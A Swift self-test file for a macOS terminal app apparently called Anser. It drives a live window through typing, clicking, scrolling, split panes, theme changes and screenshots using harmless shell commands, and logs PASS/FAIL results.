import AppKit
import GhosttyKit
import AnserCore

/// End-to-end check of the live app, for development:
///   ANSER_SELFTEST=/tmp/out.txt build/Anser.app/Contents/MacOS/Anser
/// Drives a real pane through the same code paths as typing and clicking,
/// writes PASS/FAIL lines, then quits. Its commands are removed from history.
enum SelfTest {
    private static var lines: [String] = []
    private static var out = ""

    static func runIfRequested() {
        guard let path = ProcessInfo.processInfo.environment["ANSER_SELFTEST"] else { return }
        out = path
        guard let pane = AppDelegate.shared.currentPane, let wc = pane.windowController else {
            check("window opened", false); finish(); return
        }
        if ProcessInfo.processInfo.environment["ANSER_SELFTEST_ONLY"] == "history" {
            Task { @MainActor in await historyShots(pane); finish() }
            return
        }
        if ProcessInfo.processInfo.environment["ANSER_SELFTEST_ONLY"] == "input" {
            Task { @MainActor in await inputShots(pane, wc); finish() }
            return
        }
        if ProcessInfo.processInfo.environment["ANSER_SELFTEST_ONLY"] == "resize" {
            Task { @MainActor in await resizeChecks(pane, wc); finish() }
            return
        }
        if ProcessInfo.processInfo.environment["ANSER_SELFTEST_ONLY"] == "adopt" {
            Task { @MainActor in for r in await adoptChecks() { check(r.0, r.1, r.2) }; finish() }
            return
        }
        if ProcessInfo.processInfo.environment["ANSER_SELFTEST_ONLY"] == "perf" {
            Task { @MainActor in await perfChecks(pane, wc); finish() }
            return
        }
        if ProcessInfo.processInfo.environment["ANSER_SELFTEST_ONLY"] == "script" {
            Task { @MainActor in await runningScriptChecks(pane); finish() }
            return
        }
        if ProcessInfo.processInfo.environment["ANSER_SELFTEST_ONLY"] == "theme" {
            Task { @MainActor in await themeOverrideChecks(wc); finish() }
            return
        }
        if ProcessInfo.processInfo.environment["ANSER_SELFTEST_ONLY"] == "processes" {
            Task { @MainActor in await processChecks(pane, wc); finish() }
            return
        }
        if ProcessInfo.processInfo.environment["ANSER_SELFTEST_ONLY"] == "tallinput" {
            Task { @MainActor in Services.shared.setSingleScrollForTest(false); await inputScrollChecks(pane); finish() }
            return
        }
        if ProcessInfo.processInfo.environment["ANSER_SELFTEST_ONLY"] == "editor" {
            Task { @MainActor in await fileEditorChecks(pane); finish() }
            return
        }
        if ProcessInfo.processInfo.environment["ANSER_SELFTEST_ONLY"] == "cont" {
            Task { @MainActor in await proseAndContinuationChecks(pane); finish() }
            return
        }
        if ProcessInfo.processInfo.environment["ANSER_SELFTEST_ONLY"] == "doc" {
            Task { @MainActor in await documentChecks(pane); finish() }
            return
        }
        if ProcessInfo.processInfo.environment["ANSER_SELFTEST_ONLY"] == "panefocus" {
            Task { @MainActor in await emptyAreaFocusChecks(pane, wc); finish() }
            return
        }
        if ProcessInfo.processInfo.environment["ANSER_SELFTEST_ONLY"] == "stop" {
            Task { @MainActor in await stopChecks(pane); finish() }
            return
        }
        if ProcessInfo.processInfo.environment["ANSER_SELFTEST_ONLY"] == "window" {
            // A few short commands, window in front, for scripts/window-shot.sh to capture.
            Task { @MainActor in
                _ = await wait(15) { pane.session.integrated && pane.session.atPrompt }
                for c in ["echo hello # anser-selftest", "ls / | head -4 # anser-selftest", "false # anser-selftest"] {
                    pane.run(c)
                    _ = await wait(5) { pane.session.atPrompt && pane.session.blocks.last?.command == c }
                }
                NSApp.activate(ignoringOtherApps: true)
                wc.window?.makeKeyAndOrderFront(nil)
                pane.focus()
                let shotEnv = ProcessInfo.processInfo.environment
                // Optional window size ("700x400"), to see a narrow or short window.
                if let size = shotEnv["ANSER_SHOT_SIZE"]?.split(separator: "x").compactMap({ Double($0) }), size.count == 2, let w = wc.window {
                    w.setContentSize(NSSize(width: size[0], height: size[1]))
                    await sleep(0.5)
                }
                // Optional command left running (or finished) when the picture is taken.
                if let cmd = shotEnv["ANSER_SHOT_RUN"], !cmd.isEmpty {
                    pane.run(cmd.replacingOccurrences(of: "\\n", with: "\n"))
                    await sleep(Double(shotEnv["ANSER_SHOT_WAIT"] ?? "") ?? 2)
                }
                // Optional text in the input, e.g. a long command, to see how it looks.
                if let t = shotEnv["ANSER_SHOT_INPUT"], !t.isEmpty { pane.editor.setTextForTests(t.replacingOccurrences(of: "\\n", with: "\n")) }
                // Optional: scroll the input up by this many wheel steps (real events), like a trackpad.
                if let n = Int(shotEnv["ANSER_SHOT_INPUT_SCROLL"] ?? ""), n > 0 {
                    pane.window?.makeFirstResponder(pane.editor)
                    pane.needsLayout = true; pane.layoutSubtreeIfNeeded()
                    pane.editor.scrollRangeToVisible(pane.editor.selectedRange())
                    await sleep(0.4)
                    let sv = pane.editorScroll
                    for _ in 0..<n {
                        if let cg = CGEvent(scrollWheelEvent2Source: nil, units: .pixel, wheelCount: 1, wheel1: 40, wheel2: 0, wheel3: 0),
                           let ev = NSEvent(cgEvent: cg) { pane.editor.scrollWheel(with: ev) }
                        await sleep(0.03)
                    }
                    note("input scrolled to \(Int(sv.contentView.bounds.minY)) of \(Int(pane.editor.frame.height))")
                    func f(_ v: NSView) -> String { let r = pane.convert(v.bounds, from: v); return "\(Int(r.minY))-\(Int(r.maxY))" }
                    note("geometry: card \(f(pane.card)) scroll \(f(sv)) clip \(f(sv.contentView)) insets \(sv.contentInsets) auto \(sv.automaticallyAdjustsContentInsets) gutter \(f(pane.gutterForTest)) bar \(f(pane.bar)) strip \(pane.bar.subviews.map { "\(Swift.type(of: $0)):\(f($0))" }.joined(separator: " "))")
                }
                // Optional menu items to choose, by title, e.g. "Sidebar|Saved Panel|Settings…".
                for title in (shotEnv["ANSER_SHOT_MENU"] ?? "").split(separator: "|").map(String.init) {
                    func find(_ m: NSMenu) -> (NSMenu, Int)? {
                        for (i, item) in m.items.enumerated() {
                            if item.title == title, item.action != nil { return (m, i) }
                            if let sub = item.submenu, let hit = find(sub) { return hit }
                        }
                        return nil
                    }
                    if let main = NSApp.mainMenu, let (m, i) = find(main) { m.update(); m.performActionForItem(at: i) } else { note("no menu item \(title)") }
                    await sleep(0.8)
                }
                await sleep(1)
                if !pane.editor.string.isEmpty { note("input \(pane.editor.string.debugDescription) issues \(pane.editor.issues.map(\.message))") }
                note("input line top \(Int(pane.barTopForTest)), follows output: \(pane.followTop != nil)")
                finish()
            }
            return
        }
        if ProcessInfo.processInfo.environment["ANSER_SELFTEST_ONLY"] == "profile" {
            Task { @MainActor in await profileChecks(pane, wc); finish() }
            return
        }
        if ProcessInfo.processInfo.environment["ANSER_SELFTEST_ONLY"] == "branch" {
            Task { @MainActor in await branchWatchChecks(pane, tmp: NSTemporaryDirectory()); finish() }
            return
        }
        if ProcessInfo.processInfo.environment["ANSER_SELFTEST_ONLY"] == "crash1" {
            Task { @MainActor in await crashBefore(pane) }
            return
        }
        if ProcessInfo.processInfo.environment["ANSER_SELFTEST_ONLY"] == "crash2" {
            Task { @MainActor in for r in await crashAfter(wc) { check(r.0, r.1, r.2) }; finish() }
            return
        }
        if ProcessInfo.processInfo.environment["ANSER_SELFTEST_ONLY"] == "fallback" {
            Task { @MainActor in for r in await fallbackChecks(pane, wc) { check(r.0, r.1, r.2) }; finish() }
            return
        }
        if ProcessInfo.processInfo.environment["ANSER_SELFTEST_ONLY"] == "keptperf" {
            Task { @MainActor in for r in await keptPerfChecks(wc) { check(r.0, r.1, r.2) }; finish() }
            return
        }
        if ProcessInfo.processInfo.environment["ANSER_SELFTEST_ONLY"] == "direct" {
            Task { @MainActor in for r in await directChecks(pane, wc) { check(r.0, r.1, r.2) }; finish() }
            return
        }
        if ProcessInfo.processInfo.environment["ANSER_SELFTEST_ONLY"] == "busytabs" {
            Task { @MainActor in
                _ = await wait(15) { pane.session.integrated && pane.session.atPrompt }
                await closeBusyTabsCheck(pane, wc, tmp: NSTemporaryDirectory()); finish()
            }
            return
        }
        if ProcessInfo.processInfo.environment["ANSER_SELFTEST_ONLY"] == "hang" {
            Task { @MainActor in await hangChecks(); finish() }
            return
        }
        Task { @MainActor in await run(pane, wc); finish() }
    }

    /// The hang watchdog names what the main thread was stuck in.
    @MainActor
    static func hangChecks() async {
        await sleep(2)
        selfTestBlockMainThread(seconds: 4.5)
        let logged = await wait(6) { Diagnostics.shared.recentBreadcrumbs.contains { $0.contains("HANG main thread stack") } }
        let stack = Diagnostics.shared.recentBreadcrumbs.last { $0.contains("HANG main thread stack") } ?? ""
        check("a hang is logged with the main thread's stack", logged, String(stack.prefix(120)))
        check("the stack names the function that blocked", stack.contains("selfTestBlockMainThread"),
              stack.split(separator: "\n").prefix(6).joined(separator: " | "))
    }

    @inline(never)
    static func selfTestBlockMainThread(seconds: Double) {
        let end = Date().addingTimeInterval(seconds)
        var x = 0
        while Date() < end { x &+= 1 }
        if x == -1 { print(x) }
    }

    /// The input area in each state, as screenshots: prompt, typing, several lines, running, narrow, light.
    @MainActor
    static func inputShots(_ pane: PaneView, _ wc: TerminalWindowController) async {
        let s = pane.session
        guard let w = wc.window else { return }
        _ = await wait(20) { s.atPrompt }
        // A throwaway repo, so the branch chip shows.
        let repo = NSTemporaryDirectory() + "anser-selftest-input"
        pane.run("mkdir -p \(repo) && cd \(repo) && git init -q -b main 2>/dev/null; ls -la # anser-selftest")
        _ = await wait(10) { s.atPrompt && s.blocks.last?.command.hasPrefix("mkdir") == true }
        pane.run("echo 'second command' # anser-selftest")
        _ = await wait(10) { s.atPrompt && s.blocks.last?.command.hasPrefix("echo") == true }
        await sleep(2.5)
        pane.layoutSubtreeIfNeeded()
        let line = pane.inputLineForTest
        check("input: folder and branch sit in the row under the divider", line.folderInHintsRow)
        check("input: the command line uses the full width", line.editorMaxX > line.barWidth - 40,
              "editor ends \(Int(line.editorMaxX)) of \(Int(line.barWidth))")
        check("input: the hints row shows the key tips", pane.hintText.contains("complete"), pane.hintText)
        check("input: separators are drawn as dots", pane.blocksOverlay.separatorRules.contains { $0.dotted }, "\(pane.blocksOverlay.separatorRules)")
        await windowShot(w, "input-1-prompt")
        type(pane, "git sta")
        await sleep(0.8)
        await windowShot(w, "input-2-typing")
        pane.editor.string = ""
        type(pane, "for f in *.log; do")
        pane.editor.insertNewlineIgnoringFieldEditor(nil)
        type(pane, "  gzip \"$f\"")
        pane.editor.insertNewlineIgnoringFieldEditor(nil)
        type(pane, "done")
        await sleep(0.8)
        await windowShot(w, "input-3-multiline")
        pane.editor.string = ""
        pane.run("sleep 4 # anser-selftest")
        await sleep(1.5)
        check("input: running hints", pane.hintText.contains("stop"), pane.hintText)
        await windowShot(w, "input-4-running")
        _ = await wait(8) { s.atPrompt }
        let f0 = w.frame
        w.setFrame(NSRect(x: f0.minX, y: f0.minY, width: 460, height: f0.height), display: true)
        await sleep(1.5)
        pane.layoutSubtreeIfNeeded()
        let narrow = pane.inputLineForTest
        check("input: narrow window keeps the full command line", narrow.editorMaxX > narrow.barWidth - 40)
        let lines = (pane.surfaceView.viewportText() ?? "").components(separatedBy: "\n")
        let rows = (0..<14).map { r in (pane.surfaceView.rowText(r) ?? "nil").count }
        check("input: narrow separators keep their dots", pane.blocksOverlay.separatorRules.count >= 2,
              "lines: " + lines.prefix(14).map { "\($0.count):\($0.prefix(12))" }.joined(separator: " | ") + " rows: \(rows)")
        await windowShot(w, "input-5-narrow")
        await sleep(3)
        await windowShot(w, "input-5b-narrow-later")
        w.setFrame(f0, display: true)
        try? #"{"appearance":{"theme":"GitHub Light Default"}}"#.write(to: AnserConfig.fileURL, atomically: true, encoding: .utf8)
        _ = await wait(5) { !GhosttyRuntime.shared.theme.isDark }
        await sleep(1.5)
        await windowShot(w, "input-6-light")
        pane.run("cd ~ && rm -rf \(repo) # anser-selftest")
        _ = await wait(8) { s.atPrompt }
    }

    /// Clicking the empty space under a pane's input line (above its footer) focuses that pane.
    @MainActor
    static func emptyAreaFocusChecks(_ pane: PaneView, _ wc: TerminalWindowController) async {
        // The space under the input only exists while it follows the output (an opt-in setting).
        Services.shared.setInlineInputForTest(true)
        _ = await wait(10) { pane.session.atPrompt }
        pane.run("clear # anser-selftest")
        _ = await wait(10) { pane.session.atPrompt }
        wc.split(pane, vertical: true)
        guard let other = wc.focusedPane, other !== pane, let window = wc.window else { check("clicking the gap above the input focuses that pane", false, "no split"); return }
        _ = await wait(10) { other.session.atPrompt && other.editorUsable }
        window.contentView?.layoutSubtreeIfNeeded()
        // Click the space between a pane's input line and its footer, both ways (the new pane may show its welcome).
        func click(into target: PaneView) async -> String {
            window.contentView?.layoutSubtreeIfNeeded()
            // The empty gap between the last output line and the input line above it.
            // (The panes were just cleared, so everything above the input is empty.)
            // The bigger empty stretch of terminal beside the input line: above it when the input rests at the bottom, below it when it follows a short output.
            let r = target.convert(target.bar.bounds, from: target.bar), sf = target.surfaceView.frame
            let above = sf.maxY - r.maxY, below = r.minY - sf.minY
            let bar = above > below ? r.maxY : r.minY
            let outBottom = above > below ? sf.maxY : sf.minY
            let inPane = NSPoint(x: target.bounds.midX, y: above > below ? r.maxY + min(60, above / 2) : r.minY - min(60, below / 2))
            let inWindow = target.convert(inPane, to: nil)
            PaneView.clickTypeForTests = .leftMouseDown
            let hit = window.contentView?.superview?.hitTest(inWindow) ?? window.contentView?.hitTest(inWindow)
            PaneView.clickTypeForTests = nil
            if let e = NSEvent.mouseEvent(with: .leftMouseDown, location: inWindow, modifierFlags: [], timestamp: ProcessInfo.processInfo.systemUptime,
                                          windowNumber: window.windowNumber, context: nil, eventNumber: 0, clickCount: 1, pressure: 1),
               let up = NSEvent.mouseEvent(with: .leftMouseUp, location: inWindow, modifierFlags: [], timestamp: ProcessInfo.processInfo.systemUptime,
                                           windowNumber: window.windowNumber, context: nil, eventNumber: 0, clickCount: 1, pressure: 0) {
                window.sendEvent(e); window.sendEvent(up)
            }
            let moved = await wait(2) { wc.focusedPane === target }
            await sleep(0.3)
            let typing = window.firstResponder === target.editor
            return (moved && typing ? "ok" : (moved ? "MISSED-editor(\(window.firstResponder.map { String(describing: Swift.type(of: $0)) } ?? "nil"))" : "MISSED")) + " hit \(hit.map { String(describing: Swift.type(of: $0)) } ?? "nil") y \(Int(inPane.y)) (input top \(Int(bar)), output bottom \(Int(outBottom)))"
        }
        let follows = Services.shared.config.inlineInput
        var toFirst = "", toNew = ""
        for inline in [false, true] {
            Services.shared.setInlineInputForTest(inline)
            pane.needsLayout = true; other.needsLayout = true
            await sleep(0.3)
            let a = await click(into: pane), b = await click(into: other)
            toFirst += (inline ? " · following: " : "at bottom: ") + a
            toNew += (inline ? " · following: " : "at bottom: ") + b
        }
        Services.shared.setInlineInputForTest(follows)
        check("clicking the empty gap beside the input focuses that pane", !toFirst.contains("MISSED") && !toNew.contains("MISSED"),
              "first: \(toFirst) · new: \(toNew)")
        // A window that isn't in front: the first click reaches the pane (focusing it) instead of only raising the window.
        let firstClick = [pane.surfaceView.acceptsFirstMouse(for: nil), pane.editor.acceptsFirstMouse(for: nil),
                          pane.card.acceptsFirstMouse(for: nil), pane.bar.acceptsFirstMouse(for: nil)]
        // Another window in front; one click under the input of the first window's other pane.
        let before = Set(NSApp.windows.map(ObjectIdentifier.init))
        AppDelegate.shared.newWindow(cwd: nil)
        let front = await wait(10) { NSApp.windows.contains { !before.contains(ObjectIdentifier($0)) && $0.isKeyWindow } }
        let target = wc.focusedPane === pane ? other : pane
        let r = await click(into: target)
        check("a first click in a background window reaches the pane", !firstClick.contains(false) && front && r.hasPrefix("ok") && window.isKeyWindow,
              "accepts \(firstClick) · other window in front \(front) · click: \(r) · window key \(window.isKeyWindow)")
        for w in NSApp.windows where !before.contains(ObjectIdentifier(w)) && w.windowController is TerminalWindowController { w.close() }
        window.makeKeyAndOrderFront(nil)
        wc.close(other)

        // With the setting off the input rests on the status row; the strip between them shows only
        // when it has something (a hint while typing, Edit & retry after a failure).
        Services.shared.setInlineInputForTest(false)
        func settle() async { await sleep(0.4); pane.needsLayout = true; pane.layoutSubtreeIfNeeded() }
        func onStatusRow() -> Bool { abs(pane.bar.frame.minY - pane.footer.frame.maxY) < 0.5 }
        pane.focus()
        pane.run("true # anser-selftest")
        _ = await wait(10) { pane.session.atPrompt }
        await settle()
        let idle = !pane.stripVisible && onStatusRow() && !pane.footer.isHidden
        pane.editor.setTextForTests("git commit -m x")
        await settle()
        let typing = pane.stripVisible && !pane.strip.isHidden && pane.bar.frame.minY >= pane.strip.frame.maxY - 0.5
            && pane.surfaceView.frame.minY >= pane.bar.frame.maxY - 0.5
        pane.editor.setTextForTests("")
        await settle()
        let cleared = !pane.stripVisible && onStatusRow()
        pane.run("false # anser-selftest")
        _ = await wait(10) { pane.session.atPrompt }
        await settle()
        let failed = pane.stripVisible && pane.fixChip.superview === pane.strip && !pane.fixChip.isHidden
        pane.run("true # anser-selftest")
        _ = await wait(10) { pane.session.atPrompt }
        await settle()
        check("the status strip shows only when it has something, pushing the input up",
              idle && typing && cleared && failed && !pane.stripVisible && onStatusRow(),
              "idle \(idle) typing \(typing) cleared \(cleared) failed \(failed) after \(pane.stripVisible) input \(pane.bar.frame) strip \(pane.strip.frame) footer \(pane.footer.frame)")
        Services.shared.setInlineInputForTest(true)
    }

    /// Text that reads like a letter asks before running; a shell left waiting for a closing quote says so, and Cancel gets the prompt back.
    @MainActor
    static func proseAndContinuationChecks(_ pane: PaneView) async {
        let s = pane.session
        _ = await wait(15) { s.atPrompt && pane.editorUsable }
        let before = s.blocks.count
        let letter = "Hi Sam,\nThanks for the survey. We've read it and we'd like to talk about the roof first.\nKind regards, anser-selftest"
        pane.submitFromEditor(letter)
        let asked = await wait(2) { pane.lastConfirmation?.messageText == "This looks like text, not a command" }
        if let a = pane.lastConfirmation, let w = pane.window { w.endSheet(a.window, returnCode: .alertFirstButtonReturn) }
        let kept = await wait(2) { pane.lastConfirmation == nil && pane.editor.string == letter }
        await sleep(0.5)
        let ran = s.blocks.contains { $0.command.contains("We've read it") } || (s.running?.command.contains("We've read it") ?? false)
        check("text that reads like a letter asks before running, and Keep Editing puts it back", asked && kept && !ran,
              "asked \(asked) · back in the input \(kept) · ran \(ran) · blocks \(before)→\(s.blocks.count) (last: \(s.blocks.last?.command.prefix(40) ?? ""))")
        pane.editor.setTextForTests("")
        // A command left with an open quote: the shell waits for more, Anser says so, the chip cancels it.
        pane.run("echo 'anser-selftest-open-quote")
        let waiting = await wait(5) { s.waitingForMore != nil }
        let raw = s.waitingForMore ?? "nil"
        pane.refreshBar()
        let label = pane.waitChip.isHidden ? "" : pane.waitChipTextForTest
        pane.waitChip.onClick?()
        let back = await wait(5) { s.atPrompt && s.waitingForMore == nil }
        pane.refreshBar()
        check("a shell waiting for a closing quote shows it, and Cancel gets the prompt back",
              waiting && label.contains("closing ' quote") && back && pane.waitChipTextForTest.isEmpty,
              "state \(raw) · chip \"\(label)\" · prompt back \(back) · chip after \"\(pane.waitChipTextForTest)\"")
    }

    /// One page: output and input are one document that scrolls together.
    @MainActor
    static func documentChecks(_ pane: PaneView) async {
        let s = pane.session
        Services.shared.setInlineInputForTest(true)
        _ = await wait(15) { s.atPrompt && pane.editorUsable }
        func settle() async { await sleep(0.3); pane.needsLayout = true; pane.layoutSubtreeIfNeeded() }
        func wheel(_ dy: Int32) -> NSEvent? {
            CGEvent(scrollWheelEvent2Source: nil, units: .pixel, wheelCount: 1, wheel1: dy, wheel2: 0, wheel3: 0).flatMap { NSEvent(cgEvent: $0) }
        }
        func top() -> String { (pane.surfaceView.viewportText() ?? "").split(separator: "\n").first.map(String.init) ?? "" }
        let bottomEdge = PaneView.statusHeight
        guard pane.documentMode else { check("one page is on", false, "documentMode off"); return }
        // Short output: the input right under it, the terminal at rest.
        pane.run("clear # anser-selftest")
        _ = await wait(10) { s.atPrompt && s.blocks.last?.command.hasPrefix("clear") == true }
        pane.run("echo one-page-short # anser-selftest")
        _ = await wait(10) { s.atPrompt && s.blocks.last?.command.contains("one-page-short") == true }
        await settle()
        let size0 = pane.surfaceView.frame.size
        let shortUnder = pane.bar.frame.minY > PaneView.statusHeight + 60
        check("one page: with short output the input sits right under it", shortUnder,
              "input \(Int(pane.bar.frame.minY))-\(Int(pane.bar.frame.maxY)) · terminal \(pane.surfaceView.frame)")
        // Output that arrives after the prompt (a background job) moves the input down on its own,
        // without another command or a forced layout.
        pane.run("sh -c 'sleep 0.8; printf \"late-1\\nlate-2\\nlate-3\\nlate-4\\nlate-5\\n\"' & # anser-selftest")
        _ = await wait(10) { s.atPrompt && s.blocks.last?.command.contains("late-1") == true }
        _ = await wait(5) { (pane.surfaceView.viewportText() ?? "").contains("late-5") }
        await sleep(2.5)
        var lateGap: CGFloat = 0
        if let surface = pane.surfaceView.surface {
            var x = 0.0, y = 0.0, cw = 0.0, ch = 0.0
            ghostty_surface_ime_point(surface, &x, &y, &cw, &ch)
            let cursorBottom = pane.surfaceView.frame.minY + pane.surfaceView.frame.height - CGFloat(y)
            // The input's first text line sits on the cursor's row (a hidden prompt) or below it,
            // never over the output's last line.
            let ed = pane.editor
            let cardTop = pane.convert(ed.bounds, from: ed).maxY - ed.textContainerInset.height
            lateGap = cursorBottom + CGFloat(ch) - cardTop
            note("late output: cursor bottom \(cursorBottom) · card top \(cardTop) · bar \(pane.bar.frame) · terminal \(pane.surfaceView.frame) · cached \(pane.docCursorTop.map { "\($0)" } ?? "nil") rows \(pane.docRows) atBottom \(pane.viewportAtBottom) · follow \(pane.followStatsForTest) timer \(pane.followTimerIntervalForTest.map { "\($0)" } ?? "off") doc \(pane.documentMode) running \(s.running != nil) atPrompt \(s.atPrompt)")
        }
        check("one page: late output moves the input below it by itself", lateGap > -1,
              "input top is \(Int(-lateGap))pt above the cursor row's bottom")
        // Output long after the prompt (the regular checks have slowed down): the input still
        // moves at once, on the terminal's own redraw.
        pane.run("sh -c 'sleep 3.5; printf \"later-1\\nlater-2\\nlater-3\\nlater-4\\n\"' & # anser-selftest")
        _ = await wait(10) { s.atPrompt && s.blocks.last?.command.contains("later-1") == true }
        _ = await wait(8) { (pane.surfaceView.viewportText() ?? "").contains("later-4") }
        await sleep(0.3)
        var laterGap: CGFloat = -999
        if let surface = pane.surfaceView.surface {
            var x = 0.0, y = 0.0, cw = 0.0, ch = 0.0
            ghostty_surface_ime_point(surface, &x, &y, &cw, &ch)
            let cursorBottom = pane.surfaceView.frame.minY + pane.surfaceView.frame.height - CGFloat(y)
            let ed = pane.editor
            laterGap = cursorBottom + CGFloat(ch) - (pane.convert(ed.bounds, from: ed).maxY - ed.textContainerInset.height)
            note("later output: timer \(pane.followTimerIntervalForTest.map { "\($0)" } ?? "off") · follow \(pane.followStatsForTest)")
        }
        check("one page: output long after the prompt moves the input at once", laterGap > -1,
              "input top is \(Int(-laterGap))pt above the cursor row's bottom 0.3s after the output")
        // A program that moves the cursor up to redraw lines (brew's downloads): the running
        // command's card stays below everything it drew, not under the cursor.
        pane.run("clear # anser-selftest")
        _ = await wait(10) { s.atPrompt && s.blocks.last?.command.hasPrefix("clear") == true }
        pane.run("printf 'redraw-%s\\n' 1 2 3 4 5 6 7 8; printf '\\033[6A'; sleep 3 # anser-selftest")
        _ = await wait(5) { (pane.surfaceView.viewportText() ?? "").contains("redraw-8") }
        await sleep(1)
        var redrawGap: CGFloat = -999
        if let surface = pane.surfaceView.surface,
           let row = (0..<80).last(where: { pane.surfaceView.rowText($0)?.contains("redraw-8") == true }) {
            let cellH = pane.surfaceView.frame.height / CGFloat(max(1, Int(ghostty_surface_size(surface).rows)))
            let lastBottom = pane.surfaceView.frame.maxY - CGFloat(row + 1) * cellH
            let cardTop = pane.convert(pane.card.bounds, from: pane.card).maxY
            redrawGap = lastBottom - cardTop
            note("redraw: last row \(row) bottom \(Int(lastBottom)) · card top \(Int(cardTop)) · running \(pane.showRunning)")
        }
        check("one page: a program redrawing lines above its cursor isn't covered by the running card", redrawGap > -2,
              "card top is \(Int(-redrawGap))pt over the last line of output")
        _ = await wait(6) { s.atPrompt }
        pane.run("clear # anser-selftest")
        _ = await wait(10) { s.atPrompt && s.blocks.last?.command.hasPrefix("clear") == true }
        pane.run("echo one-page-short # anser-selftest")
        _ = await wait(10) { s.atPrompt && s.blocks.last?.command.contains("one-page-short") == true }
        await settle()
        // Long output: the input rests on the strip, the output ends right above it.
        pane.run("seq 1 300 # anser-selftest")
        _ = await wait(10) { s.atPrompt && s.blocks.last?.command.hasPrefix("seq 1 300") == true }
        await settle()
        let size1 = pane.surfaceView.frame.size
        let restsLow = pane.bar.frame.minY <= PaneView.statusHeight + PaneView.stripHeight + 0.5
        check("one page: with long output the input rests at the bottom, right under it", restsLow,
              "input bottom \(Int(pane.bar.frame.minY)) · terminal origin \(Int(pane.surfaceView.frame.minY))")
        // A huge input: the page ends at its caret, the terminal keeps its size.
        let text = (1...150).map { "echo page-\($0) # anser-selftest" }.joined(separator: "\n")
        pane.window?.makeFirstResponder(pane.editor)
        pane.editor.setCommand(text)
        await settle(); await settle()
        let size2 = pane.surfaceView.frame.size
        let ed = pane.editor, lm = ed.layoutManager!
        lm.ensureLayout(for: ed.textContainer!)
        var caret = lm.lineFragmentRect(forGlyphAt: max(0, lm.numberOfGlyphs - 1), effectiveRange: nil)
        caret.origin.y += ed.textContainerInset.height
        let caretInPane = pane.convert(caret, from: ed)
        let visibleTop = pane.bounds.height
        func f(_ v: NSView) -> String { let r = pane.convert(v.bounds, from: v); return "\(Int(r.minY))-\(Int(r.maxY))" }
        note("page geometry: bar \(f(pane.bar)) card \(f(pane.card)) scroll \(f(pane.editorScroll)) clip \(pane.editorScroll.contentView.bounds) editor \(ed.frame) raw caret \(caret) len \((ed.string as NSString).length) sel \(ed.selectedRange()) max \(Int(pane.docScrollMax)) rows \(pane.docRows) terminal \(pane.surfaceView.frame)")
        let caretShown = caretInPane.minY >= bottomEdge - 1 && caretInPane.maxY <= visibleTop + 1
        check("one page: a huge input ends at its caret, in view", caretShown && pane.docScroll < 1,
              "caret \(Int(caretInPane.minY))-\(Int(caretInPane.maxY)) of 0-\(Int(visibleTop)) · page scrolled \(Int(pane.docScroll))")
        check("one page: the terminal never changes size (no redraw by the shell)", size0 == size1 && size1 == size2,
              "\(size0) · \(size1) · \(size2)")
        // Scroll back: the input slides down, then the history comes in; forward brings it all back.
        let barTop0 = pane.bar.frame.maxY, liveTop = top()
        for _ in 0..<6 { if let e = wheel(40) { pane.surfaceView.scrollWheel(with: e) } }
        await settle()
        let slid = pane.docScroll > 200 && pane.docRows == 0
        for _ in 0..<200 { if let e = wheel(60) { pane.editorScroll.scrollWheel(with: e) } }
        await settle()
        _ = await wait(2) { top() != liveTop }
        let inHistory = pane.docRows > 0 && top() != liveTop && pane.bar.isHidden == false
        let inputGone = pane.bar.frame.height < 1
        for _ in 0..<400 { if let e = wheel(-80) { pane.surfaceView.scrollWheel(with: e) } }
        let afterWheel = pane.docScroll
        await settle()
        note("page after scrolling forward: \(Int(afterWheel)) → \(Int(pane.docScroll)) (max \(Int(pane.docScrollMax)), rows \(pane.docRows), active \(pane.unifiedScrollActive))")
        _ = await wait(2) { top() == liveTop }
        let back = pane.docScroll < 0.5 && pane.docRows == 0 && top() == liveTop && abs(pane.bar.frame.maxY - barTop0) < 1
        checkOnScreen("one page: scrolling back slides the input down, then into the history, and back",
              slid && inHistory && inputGone && back,
              "slid \(slid) · history \(inHistory) (rows \(pane.docRows)) · input out of view \(inputGone) · back \(back) (scroll \(Int(pane.docScroll)), top \(top()))")
        // Typing while scrolled up brings the caret back into view.
        for _ in 0..<6 { if let e = wheel(60) { pane.surfaceView.scrollWheel(with: e) } }
        await settle()
        let up = pane.docScroll
        pane.editor.insertText("x", replacementRange: pane.editor.selectedRange())
        await settle()
        check("one page: typing brings the caret back into view", up > 100 && pane.docScroll < 1, "scrolled \(Int(up)) → \(Int(pane.docScroll))")
        pane.editor.setTextForTests("")
        await settle()
        await jointSelectionChecks(pane)
        await splitDocumentChecks(pane)
    }

    /// How far the input's first text line sits below the end of the output (negative: it covers output).
    @MainActor
    static func inputGapBelowOutput(_ pane: PaneView) -> CGFloat {
        guard let surface = pane.surfaceView.surface else { return -999 }
        var x = 0.0, y = 0.0, cw = 0.0, ch = 0.0
        ghostty_surface_ime_point(surface, &x, &y, &cw, &ch)
        let cursorBottom = pane.surfaceView.frame.minY + pane.surfaceView.frame.height - CGFloat(y)
        let ed = pane.editor
        return cursorBottom + CGFloat(ch) - (pane.convert(ed.bounds, from: ed).maxY - ed.textContainerInset.height)
    }

    /// One page in split panes: each pane keeps its input under its own output, scrolls on its own,
    /// and the terminal stays inside its pane.
    @MainActor
    static func splitDocumentChecks(_ pane: PaneView) async {
        guard let wc = pane.window?.windowController as? TerminalWindowController else { check("split one page: window", false); return }
        wc.split(pane, vertical: false)
        guard let other = wc.focusedPane, other !== pane else { check("split one page: a split opens", false); return }
        _ = await wait(15) { other.session.atPrompt && other.editorUsable }
        func settleBoth() async { await sleep(0.4); for p in [pane, other] { p.needsLayout = true; p.layoutSubtreeIfNeeded() } }
        for p in [pane, other] {
            p.run("clear # anser-selftest")
            _ = await wait(10) { p.session.atPrompt && p.session.blocks.last?.command.hasPrefix("clear") == true }
        }
        pane.run("echo split-top # anser-selftest")
        other.run("seq 1 120 # anser-selftest")
        _ = await wait(10) { pane.session.atPrompt && other.session.atPrompt && other.session.blocks.last?.command.hasPrefix("seq") == true }
        await settleBoth()
        let docs = pane.documentMode && other.documentMode
        let gaps = [inputGapBelowOutput(pane), inputGapBelowOutput(other)]
        check("split one page: each pane's input sits under its own output", docs && gaps.allSatisfy { $0 > -1 },
              "one page \(docs) · gaps \(gaps.map { Int($0) })")
        let inside = [pane, other].allSatisfy { p in
            let sf = p.surfaceView.frame, bar = p.bar.frame
            return p.clipsToBounds && bar.minY >= -0.5 && bar.maxY <= p.bounds.height + 0.5 && sf.width <= p.bounds.width + 0.5
        }
        check("split one page: the input and terminal stay inside their pane", inside,
              [pane, other].map { "pane \($0.bounds.size) bar \($0.bar.frame) term \($0.surfaceView.frame)" }.joined(separator: " | "))
